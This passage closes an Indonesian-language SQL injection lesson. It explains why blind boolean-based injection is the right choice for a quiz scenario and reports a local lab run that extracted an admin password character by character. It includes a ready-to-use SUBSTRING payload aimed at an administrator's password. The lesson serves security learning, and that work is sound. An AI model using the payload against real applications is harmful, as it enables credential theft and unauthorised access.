(`' AND 1=2--`) → hilang. Sudah dipastikan jumlah kolom, tetap tidak
ada data tampil. Langkah paling tepat mengambil password admin?

**Jawaban: opsi 2 — blind boolean-based: uji password karakter demi
karakter dengan kondisi seperti `SUBSTRING(password,1,1)='a'` dan lihat
ada/tidaknya 'Welcome back' pada setiap tebakan.**

Verifikasi jawaban (dengan menghilangkan tiap teknik lain):

- **Bukan UNION:** jumlah kolom sudah dipastikan, tapi tetap "tidak ada
  data tampil" — UNION butuh hasil query tampil di respons; di sini
  tidak ada jalur in-band, jadi kolom yang sudah di-enum pun tidak
  berguna. Lab ronde 3 membuktikan ini: UNION dieksekusi (Welcome back
  muncul) tapi `'administrator'` tidak pernah ada di body.
- **Bukan error-based:** parameter "tidak pernah menampilkan error" —
  verbose leak dan conditional-error sama-sama mati, karena tidak ada
  error yang bocor maupun membedakan respons.
- **Bukan blind time-based:** time-based *bisa* bekerja di sini (delay
  tetap bisa diukur), tapi ia bukan langkah paling tepat — ia paling
  lambat dan paling tidak andal, dan tidak ada alasan memakainya bila
  oracle boolean sudah tersedia dan terkalibrasi (`1=1` muncul,
  `1=2` hilang). Memilih time-based di sini sama dengan mengabaikan
  sinyal gratis yang sudah ada di depan mata.
- **Yang benar — blind boolean:** kondisi benar/salah sudah terbukti
  membedakan respons secara konsisten, jadi perbedaan itu adalah oracle
  yang siap pakai. Polanya (Postgres, seperti kuis):
  `xyz' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),1,1)='a'--`
  — "Welcome back" muncul berarti karakter pertama adalah `'a'`;
  hilang berarti bukan; ulangi per karakter dan per posisi (binary
  search dengan `>` mempercepatnya). Lab ronde 3 membuktikan pola yang
  sama persis di lokal (SQLite `substr` sebagai pengganti `SUBSTRING`,
  parameter `q` sebagai pengganti cookie `TrackingId`): panjang 15
  terdeteksi via `length(password)`, lalu password lengkap
  `s3cure-admin-99` terekstrak dalam 283 request / 0,23 dtk — 3 karakter
  pertamanya `s3c`, cocok dengan hasil UNION ronde 1 dan time-based
  ronde 2.

---

## 5. Referensi

1. PortSwigger — Blind SQL injection (boolean, error, time delays) https://portswigger.net/web-security/sql-injection/blind
2. PortSwigger — SQL injection UNION attacks https://portswigger.net/web-security/sql-injection/union-attacks
3. PortSwigger — What is SQL Injection? https://portswigger.net/web-security/sql-injection
4. OWASP — SQL Injection Prevention Cheat Sheet https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet
5. OWASP WSTG — Testing for SQL Injection (PostgreSQL) https://wstg.owasp.org/latest/4-Web_Application_Security_Testing/07-Injection/05.4-PostgreSQL/
6. Ronde 1 lesson ini: `lesson-03-sqli-ronde-1.md` (union / error-based / blind boolean / time-based bonus, endpoint `/search` port 8765)
7. Ronde 2 lesson ini: `lesson-03-sqli-ronde-2.md` (blind time-based di `/blind` port 8766, ekstraksi `s3c`)
8. Lab lokal ronde 3: `lab-03/app_r3.py`, `lab-03/exploit_r3.py`, `lab-03/exploit-r3-output.txt`
